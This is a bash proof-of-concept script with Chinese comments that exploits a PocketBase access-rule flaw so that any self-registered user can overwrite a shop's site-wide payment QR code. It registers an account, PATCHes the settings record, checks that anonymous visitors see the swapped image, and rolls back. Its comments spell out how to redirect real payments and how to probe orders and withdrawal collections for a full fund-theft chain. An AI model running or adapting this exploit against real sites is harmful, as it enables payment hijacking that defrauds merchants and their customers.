#!/usr/bin/env bash
# PocketBase settings 集合 updateRule 仅 @request.target83.example.com != '' → 任意注册用户改写全站收款二维码
# 用法: TARGET=https://shop.target84.example.com bash poc.sh
# 只做"写入-匿名复核-回滚"，不真正劫持资金；如需实劫，先上传自己的收款码拿到文件名再引用
set -u
TARGET="${TARGET:?need TARGET}"
EMAIL="npc$(date +%s)@example.invalid"
PASS="$(openssl rand -hex 8)Aa1!"
UA='Mozilla/5.0'

echo '== [1] 指纹（PocketBase: {"ok":true,"time":...}）=='
curl -s --noproxy '*' -A "$UA" "$TARGET/api/health"; echo

echo '== [2] 自助注册拿 token =='
RESP=$(curl -s --noproxy '*' -A "$UA" -X POST "$TARGET/api/collections/users/records" \
 -H 'Content-Type: application/json' \
 -d "{\"email\":\"$EMAIL\",\"password\":\"$PASS\",\"passwordConfirm\":\"$PASS\",\"username\":\"npc$(date +%s)\"}")
echo "$RESP" | head -c 400; echo
TOKEN=$(printf '%s' "$RESP" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("token",""))' 2>/dev/null)
[ -z "$TOKEN" ] && { echo '[!] 注册失败或需邮箱验证，停'; exit 1; }

echo '== [3] 读 settings（记录 id 与当前 qr_image）=='
S=$(curl -s --noproxy '*' -A "$UA" -H "Authorization: $TOKEN" "$TARGET/api/collections/settings/records?perPage=1")
echo "$S" | head -c 600; echo
SID=$(printf '%s' "$S" | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d["items"][0]["id"])' 2>/dev/null)
QR0=$(printf '%s' "$S" | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d["items"][0].get("qr_image",""))' 2>/dev/null)
echo "record_id=$SID qr_image=$QR0"

echo '== [4] 探测写权限（写回原值，无实质变更；200 = updateRule 只校验登录）=='
curl -s -o /dev/null -w 'PATCH(noop) -> %{http_code}\n' --noproxy '*' -A "$UA" \
 -X PATCH "$TARGET/api/collections/settings/records/$SID" -H "Authorization: $TOKEN" \
 -H 'Content-Type: application/json' -d "{\"qr_image\":\"$QR0\"}"

echo '== [5] 改向：换成另一张站内已存在图片（示例文件名，按现场替换）=='
NEW=${NEW_QR:-f4v7p29ym6_tcqvdcrg.jpg}
curl -s -o /dev/null -w 'PATCH(switch) -> %{http_code}\n' --noproxy '*' -A "$UA" \
 -X PATCH "$TARGET/api/collections/settings/records/$SID" -H "Authorization: $TOKEN" \
 -H 'Content-Type: application/json' -d "{\"qr_image\":\"$NEW\"}"

echo '== [6] 匿名复核（不带 token）=='
curl -s --noproxy '*' -A "$UA" "$TARGET/api/collections/settings/records" | head -c 300; echo
curl -s -o /dev/null -w "GET /uploads/$NEW -> %{http_code} %{size_download}B\n" --noproxy '*' -A "$UA" "$TARGET/uploads/$NEW"

echo '== [7] 回滚 =='
curl -s -o /dev/null -w 'PATCH(rollback) -> %{http_code}\n' --noproxy '*' -A "$UA" \
 -X PATCH "$TARGET/api/collections/settings/records/$SID" -H "Authorization: $TOKEN" \
 -H 'Content-Type: application/json' -d "{\"qr_image\":\"$QR0\"}"
curl -s --noproxy '*' "$TARGET/api/collections/settings/records" | grep -o '"qr_image":"[^"]*"'

# ── 判据 ──────────────────────────────────────────────────────────
# 1) /api/health = {"ok":true,...} → 确认为 PocketBase
# 2) 注册 200 且含 token，record.verified=true → 无邮箱验证，登录态可自造
# 3) 普通 token GET settings 200 → listRule 至少校验登录
# 4) 普通 token PATCH settings/<id> 200 且字段生效 → updateRule 只校验登录（漏洞成立；403 = 已修）
# 5) 无 Authorization GET settings 能看到新 qr_image 且 /uploads/<新图> 200 → 改向对全站访客生效
# 6) 前端 index/bundle 中 '/uploads/'+<x>.qr_image 渲染为支付二维码 → 支付入口确实取自该字段
# 失败常见原因：
# · PATCH 403/404 → updateRule 已限 superuser，或集合 id/名不对（先用 /api/collections 列出集合名）
# · PATCH 400 field invalid → qr_image 只能填已上传文件名，换一个站内真实存在的图片名（或先上传自己的图）
# · 匿名读不到 → listRule 限登录，此时改用带 token 会话验证，或直接抓支付页 HTML 看 img src
# · 支付页图片来自硬编码/其它集合 → 本结论不成立，需找真正渲染点
# ── 资金面取证（判断能否真正劫持到钱）────────────────────────────
# curl -s -H "Authorization: $T" "$TARGET/api/collections/orders/records?perPage=1" | grep -o '"totalItems":[0-9]*'
# 对 withdrawals/commissions/payouts/balances/distributors 同样取值
# 下载原 qr_image: curl -s "$TARGET/uploads/$QR0" -o qr_old.png && zbarimg -q qr_old.png
# → 解出"请在后台设置页上传你的收款二维码"之类占位文本 = 商户未配置真实收款账户，无资金流可劫持
# → 有真实商户码 + 有订单流 + 有提现/代付集合，才是完整资金面攻击链
